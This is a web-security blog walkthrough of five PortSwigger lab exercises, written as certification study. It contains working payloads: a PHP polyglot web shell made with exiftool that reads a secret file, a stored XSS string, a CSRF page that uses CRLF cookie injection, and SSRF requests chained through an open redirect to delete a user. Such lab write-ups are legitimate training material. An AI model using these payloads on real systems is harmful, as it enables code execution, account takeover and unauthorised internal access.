---
layout: post
title: "The Wrong Sink: Five Cold Rolls Where Reading Beat the Panel"
date: 2026-12-03
categories: [web-security, walkthrough]
tags: [portswigger, bscp, mystery-lab, burp-suite, file-upload, dom-xss, business-logic, csrf, ssrf, open-redirect, identification]
excerpt: "Five more cold rolls on PortSwigger's real Mystery Lab, and the uncomfortable through-line is that not once did the tool hand me the answer. The worst offender was the roll where Burp confidently flagged 'Request manipulation (DOM-based)' on an xhr.open sink — and the actual XSS was a broken escapeHTML three lines below it, visible only if you read the source. Every roll came down to reading something the panel didn't surface: the bytes the upload validated, the source, the arithmetic, which cookie the token was tied to, the redirect the server quietly followed."
description: "Five cold Mystery Lab rolls where the tool's label was never the answer — Burp even named the wrong sink — and every solve lived one read deeper than the panel."
image:
  path: /assets/img/favicons/android-chrome-512x512.png
  alt: "0xdiary"
lang: en
page_id: the-wrong-sink
permalink: /posts/the-wrong-sink/
---

I was already logged in, so the lab dropped me straight past the front door onto a file-upload field, and I did the laziest thing in the whole offensive playbook: named a file `exploit.php`, pasted a one-line PHP reader into it, hit upload. Rejected. Fine — path traversal in the filename, `..%2fexploit.php`, to climb out of the avatar folder. Nothing. Twice wrong in ninety seconds, and both times for the exact same reason I hadn't bothered to check: I was arguing with the *filename* while the server was reading the file's *contents*. That gap — between the thing the tool or the UI puts in front of you and the thing you'd have found if you'd actually read what was there — is every one of these five rolls.

This is the fourth cold session on PortSwigger's real [Mystery Lab]({% post_url 2026-11-29-first-real-mystery-lab %}): no step filter, no topic hint, objective hidden on load, random across every stage. The [first run]({% post_url 2026-11-29-first-real-mystery-lab %}) was about naming the *stage* with nobody telling me. The [second]({% post_url 2026-11-30-the-scanner-named-it %}) was about how, once the Scanner names the stage, the skill drops down to the variant. The [third]({% post_url 2026-12-01-the-one-no-scanner-names %}) found the bug no scanner has a signature for. This one sharpened the next edge, and it's slightly deflating after three posts half-crediting Burp: in all five rolls the tool's label was *not where I won*, and in one roll it pointed me at the wrong bug entirely. Every solve lived in something I had to read — not something a panel printed.

## Scoreboard

| # | Lab | Stage | Interactive? | What the tool said | Where the answer actually was |
|---|---|---|---|---|---|
| 1 | RCE via polyglot web shell upload | 3 | No | — (my own guesses, both wrong) | The server validated file *contents*, not the extension or name |
| 2 | Stored DOM XSS via broken `escapeHTML` | 1 | No | Scanner: "Request manipulation (DOM-based)" on `xhr.open` | A `.replace` that fires once, three lines down in the source |
| 3 | Low-level logic flaw (32-bit integer overflow) | logic | No | — (no tool names arithmetic) | Price in cents + 2-digit cap + 32-bit total |
| 4 | CSRF token tied to a non-session cookie | 2 | Yes | — (a diagnostic, not a scan) | Which cookie the token binds to, plus a chatty search |
| 5 | SSRF with filter bypass via open redirection | 3 | No | — (manual) | A redirect the server-side client silently follows |

Two of these five — Rolls 4 and 5 — are chains: two innocuous bugs that only bite when you connect them. Hold that; it's the second thread, and it's the exam's actual shape.

## The session

### Roll 1 — Arguing with the filename while the server reads the file (RCE via polyglot upload)

The honest version is above: `exploit.php` rejected, `..%2fexploit.php` rejected, and me annoyed at a filename for ninety seconds. The reframe that unstuck it is the whole roll: **the upload wasn't checking the name, it was checking the bytes.** The server validates that the file is a genuine image — it parses it. An extension bypass or a traversal trick does nothing against that, because the thing being inspected isn't the label, it's the content.

So you give it a real image that *also* happens to be PHP. A JPEG carries an EXIF `Comment` field; put the PHP there, keep the JPEG structure intact, save it with a `.php` extension so the server executes it on request. ExifTool builds the polyglot in one line:

```bash
exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" INPUT.jpg -o polyglot.php
```

Upload it as the avatar, then request it back and scroll past the binary noise for the markers:

```http
GET /files/avatars/polyglot.php
```

The response is a valid image full of JPEG bytes, and buried in the middle: `START <secret> END`. Read it, submit it, done. **Stage 3, non-interactive** — this is remote code execution used for file read, and nobody has to click anything.

The exam lesson is the identification discipline I skipped: **before you pick a bypass, read what the upload rejects.** An extension/`Content-Type` filter and a content-validation filter look identical from the outside — both just say "no" — but they want completely different attacks. The tell is cheap: upload a plain `.php` (rejected either way), then upload a real `.jpg` renamed to `.php` (passes a content check, fails a strict extension check). That one comparison tells you whether you're fighting the name or the bytes, and I'd have saved ninety seconds by running it first instead of guessing twice.

### Roll 2 — The Scanner named the wrong sink (stored DOM XSS)

This is the roll the post is named after. I ran a scan, and Burp came back confident:

> **Request manipulation (DOM-based)** — *Data is read from `location.search` and passed to `xhr.open`.*

A real finding, with a clean dynamic-analysis trace: my canary flowed from the URL into `xhr.open`. So I spent a few minutes trying to weaponize `xhr.open` — and it goes nowhere, because that sink is harmless here. Then I did the thing the Scanner can't do for you: opened the JavaScript and read it.

```javascript
xhr.open("GET", postCommentPath + window.location.search);   // ← what the Scanner flagged
xhr.send();

function escapeHTML(html) {
  return html.replace('<', '&lt;').replace('>', '&gt;');       // ← the actual bug
}
```

`String.prototype.replace` with a string first argument **replaces only the first occurrence.** So `escapeHTML` escapes the first `<` and the first `>` and lets every subsequent one through, and `displayComments` drops the result into `innerHTML`. The Scanner flagged `xhr.open` because that's the data flow it can *prove* — source to sink, mechanically. It can't reason that a hand-rolled escape function is subtly broken, so it stayed silent about the one line that actually matters.

The payload writes itself once you've read that: burn the single replacement on a throwaway `<>`, then let the real tag through clean.

```
<><img src=1 onerror=alert(1)>
```

Posted as a comment, stored, rendered, `alert` fires. **Stage 1, non-interactive for the solve** — it's a stored comment that executes on render. The exam lesson is blunt and it's the one I keep relearning: **the Scanner names the sink it can demonstrate, not the sink that wins.** A DOM finding is a pointer to a file to read, not a verdict. Open the JavaScript, find the sink the tool pointed near, and then read the *sanitizer in front of it* — that's where the real variant lives, and no dynamic trace will show it to you.

### Roll 3 — The bug is arithmetic (low-level logic flaw)

An e-commerce with a cart, and an item I couldn't afford — the classic business-logic setup where the vulnerability isn't a sink at all, it's a number. No tool names this one, because there's no payload to reflect; there's just a total you can push somewhere it shouldn't go. The whole identification is reading three constraints off the app:

- the jacket costs **133700** — cents, not dollars;
- `POST /cart` accepts at most a **2-digit** `quantity` per request;
- the cart total is a **signed 32-bit integer**, so it wraps past **2147483647**.

Put those together and the attack is addition. Add 99 jackets per request, enough times, until the total overflows and lands on a negative number. Null payloads in Intruder do the repetition — 323 requests, concurrency pinned to 1 so they add up in order:

```http
POST /cart HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=...
Content-Type: application/x-www-form-urlencoded

productId=1&redir=PRODUCT&quantity=99
```

Then one Repeater request of `quantity=47` lands the total at **-$1221.96**, and I top the cart back up with the right quantity of a cheaper item to drag it into the $0–$100 window the checkout will accept. **Place order.** **Business logic, non-interactive** — and worth flagging that it doesn't slot cleanly into the foothold/privesc/exfil triad the exam is usually framed around; a logic flaw is its own category, and the exam does include them. The identification tell: when a shop lets you influence a total and caps your per-request input suspiciously low, think about *overflow and rounding*, not injection. The rabbit hole is concurrency — fire those 323 requests in parallel and they interleave instead of summing cleanly, and the total never reaches the wrap. Pin the resource pool to one.

### Roll 4 — Two findings, one path (CSRF token tied to a non-session cookie)

This is the roll where the skill was *connecting* two things, not finding either. Neither half is an attack on its own; together they're account takeover.

**Finding A — the token binds to the wrong cookie.** The diagnostic is a pair of cookie swaps on the `change-email` request:

- change `session=` → I get **logged out**. So `session` identifies the user.
- change `csrfKey=` → the request is just **rejected**, no logout. So `csrfKey` is a *separate* cookie, not part of the session.
- swap the `csrfKey` + `csrf` pair together, taken from another account → **accepted**.

That last result is the vulnerability. The server only checks that the `csrf` form field matches the `csrfKey` cookie — a self-consistent pair — and never checks that `csrfKey` belongs to the victim's session. So I can mint a valid `(csrfKey, csrf)` pair from *my own* account, and it'll validate in anyone's browser. The only obstacle: the victim's browser has to actually send *my* `csrfKey`.

**Finding B — the search plants cookies.** The search reflects its term into a `Set-Cookie` response header without stripping CRLF. So a request like `/?search=test%0d%0aSet-Cookie: csrfKey=MY-KEY` makes the server emit a real `Set-Cookie` header, and the browser stores it. That's how I get my `csrfKey` into the victim.

**The chain.** The exploit page, hosted on the exploit server, does both in order:

```html
<form method="POST" action="https://LAB-ID.web-security-academy.net/my-account/change-email">
    <input type="hidden" name="email" value="pwned@web-security-academy.net">
    <input type="hidden" name="csrf" value="MY-MATCHING-CSRF-TOKEN">
</form>
<img src="https://LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=MY-KEY%3b%20SameSite=None"
     onerror="document.forms[0].submit()">
```

Walk the order, because the order *is* the bug exploit: the `<img>` fires first, its response plants my `csrfKey` (with `SameSite=None` so it rides the cross-site POST), the image "fails" to load, and only then does `onerror` submit the form. The victim's browser now sends its own `session` + my planted `csrfKey` + my matching `csrf`; the pair validates; the email change applies to the victim. **Stage 2, interactive.** The trap — and it's the whole reason for the `<img onerror>` instead of a classic `<script>…submit()</script>` — is sequencing: auto-submit fires *before* the cookie is planted, the form goes out with the wrong `csrfKey`, and it fails silently. `onerror` is the "cookie is set, now shoot" signal. Plant first, submit second.

### Roll 5 — The redirect the server follows for you (SSRF via open redirection)

A stock checker with a `stockApi` parameter — the shape of SSRF — but locked down: it refuses to point at any host other than the app itself. So the direct SSRF is dead, and the question becomes whether something *inside the allowed origin* will forward me somewhere better. It does: `/product/nextProduct?path=...` drops `path` straight into the `Location` header of a redirect. An open redirect — normally a low-severity shrug — and the server-side stock client **follows redirects.**

That's the chain, and again it's two innocuous bugs: a filtered SSRF that only trusts the local app, and an open redirect *on* the local app. I point `stockApi` at the app's own redirect, and let the redirect carry the request to the internal admin interface the filter would never have let me reach directly:

```
stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin
```

The filter validates the *initial* host (the app — allowed), the server fetches it, gets a `302`, follows it to `192.168.0.12:8080`, and returns me the internal admin page. From there the same primitive carries the kill shot:

```
stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

`carlos` deleted. **Stage 3, non-interactive.** The identification tell to carry into the exam: when an SSRF parameter is restricted to a whitelisted host, stop attacking the SSRF and go hunting for an **open redirect on the whitelisted host** — the filter checks where you point, not where you end up. The rabbit hole is treating the open redirect as its own finding and reporting it as low severity; on its own it's noise, but as the delivery for a filtered SSRF it's the entire exploit.

## The pattern

Three posts in, I'd been quietly narrating a story where Burp carries more of the load each run — stage, then variant, then at least a Collaborator hit. This session is the correction. **In all five rolls the tool's label was not the answer, and in Roll 2 it was actively the wrong one.** The Scanner named `xhr.open` while the exploitable bug was a broken `escapeHTML` the tool structurally cannot see. The upload gave me a flat "no" that told me nothing about *why* until I read the bytes. The overflow, the cookie binding, the followed redirect — none of them are things a panel prints; they're things you find by reading the content, the source, the arithmetic, the diagnostic. The reps taught me to reach for Burp fast. This run taught me that Burp's output is a pointer, and the win is always one read deeper than the pointer.

The second thread is chaining, and it's the one that matters most for the exam. **Rolls 4 and 5 were each two bugs that are worthless alone.** A CSRF token tied to the wrong cookie is unexploitable until a CRLF-injecting search lets you plant that cookie; a filtered SSRF is a dead end until an open redirect on the allowed host carries you through it. In both, I found both halves quickly and still had to do the real work: *see that they were one path.* That's the exact muscle the BSCP exam trains — the exam objective is a chain across stages, and the variety isn't in the individual bugs, it's in which two connect.

The third thread is quieter and it's about honesty with myself: **the first move was wrong in Rolls 1, 2, and 5, and always for the same reason** — I accepted the surface the situation handed me instead of reading one layer under it. The filename instead of the bytes. The flagged sink instead of the sanitizer. The blocked SSRF instead of the redirect next to it. Three different disguises for the same mistake, and the fix was identical every time.

## Exam and field

**Read what the filter checks before you pick a bypass.** On an upload, a `.php` rejection and a bad-image rejection look the same and want opposite attacks; the one-shot test is a real image renamed to `.php` versus a text file renamed to `.php`. On an SSRF, a whitelist checks the host you *point at*, not the host you *land on* — so the move is an open redirect on the allowed host, not a cleverer SSRF payload.

**A DOM finding is a file to open, not a verdict.** Burp's "Request manipulation (DOM-based)" / DOM-XSS issues name the sink they can prove a flow into. The exploitable bug is often the sanitizer sitting in front of that sink — a hand-rolled `escapeHTML`, a single-pass `replace`, a blacklist with a gap. Read the JavaScript the issue points at; the variant is in the code, not the issue title.

**Some bugs are arithmetic, and no scanner names them.** A total you can influence plus a suspiciously low per-request cap is an overflow/rounding tell. Null payloads to repeat, concurrency pinned to 1 so the sums land in order.

**Catalogue chains, not bugs.** Two of five rolls were two findings each, innocuous apart, lethal together — CSRF-wrong-cookie + CRLF cookie injection, filtered-SSRF + open redirect. The exam is built out of exactly these joins. When a finding looks unexploitable alone, the question isn't "is it real?" — it's "what *second* bug would make this a path?"

**Interactive vs not.** Four of these five were non-interactive — the upload RCE, the stored XSS on render, the overflow, the SSRF — the profile you want under the clock. The one that needed a victim (Roll 4) had a sequencing trap, and the discipline is the same as every delivery trap: get the ordering provably right locally (`onerror` after the cookie, not a blind auto-submit) before you ship it to the victim.

## What comes next

Last run's "what comes next" was about making the by-hand invisible-surface sweep automatic. This run points at a different reflex: **read the thing the tool is standing next to.** When Burp flags a sink, I want opening the source to be as automatic as reading the issue title — because Roll 2 cost me minutes I'd have saved by distrusting the label on sight. And I want the chaining question — *what second bug turns this dead end into a path?* — to fire the instant a finding looks unexploitable, instead of after I've written it off. The next sessions deliberately hunt labs where the headline bug is a decoy and the exploit is a join: open-redirect-fed SSRF, cookie-injection-fed CSRF, the whole family where the win is seeing two findings as one road. When that question is a reflex and not an afterthought, I book the exam.

## Takeaways

- Before picking an upload bypass, read what the server rejects: an extension filter and a content-validation filter look identical but want opposite attacks — and a content check falls to a polyglot (real image + PHP in EXIF, saved `.php`), not to a renamed file or a traversal trick.
- The Scanner names the sink it can prove a flow into, not the sink that wins — a DOM-XSS finding is a pointer to open the JavaScript and read the *sanitizer* (a one-shot `replace`, a hand-rolled `escapeHTML`), which no dynamic trace will surface.
- Some bugs are arithmetic: a total you can influence plus a low per-request cap is a 32-bit overflow tell — Null payloads to repeat, concurrency pinned to 1 so the sums land in order.
- Chains are the exam's real shape: a CSRF token tied to a non-session cookie is dead until a CRLF-injecting search plants that cookie; a filtered SSRF is dead until an open redirect on the allowed host carries you through — find the second bug that turns a dead end into a path.
- When delivery depends on ordering (plant a cookie, then submit), use `<img onerror>` as the "now go" signal — a blind auto-submit fires before the cookie lands and fails silently.

## Useful references

- [PortSwigger Web Security Academy: File upload vulnerabilities](https://portswigger.net/web-security/file-upload) · [DOM-based vulnerabilities](https://portswigger.net/web-security/dom-based) · [Business logic vulnerabilities](https://portswigger.net/web-security/logic-flaws) · [CSRF](https://portswigger.net/web-security/csrf) · [SSRF](https://portswigger.net/web-security/ssrf)
- [PortSwigger: RCE via polyglot web shell upload](https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-polyglot-web-shell-upload) · [Low-level logic flaw](https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-low-level) · [CSRF where token is tied to non-session cookie](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-tied-to-non-session-cookie) · [SSRF with filter bypass via open redirection](https://portswigger.net/web-security/ssrf/lab-ssrf-filter-bypass-via-open-redirection-vulnerability)
- [The third cold run — the one no scanner names]({% post_url 2026-12-01-the-one-no-scanner-names %}) · [The second — the Scanner named it]({% post_url 2026-11-30-the-scanner-named-it %}) · [The first real Mystery Lab run]({% post_url 2026-11-29-first-real-mystery-lab %})
- [botesjuan — Burp Suite Certified Practitioner Exam Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study) · [My BSCP exam notes](https://github.com/matteo-brandolino/bscp-exam-notes)

*All techniques shown were performed on an isolated lab environment (PortSwigger's Web Security Academy). Running these attacks against systems you don't own or have written authorization to test is illegal in most jurisdictions.*
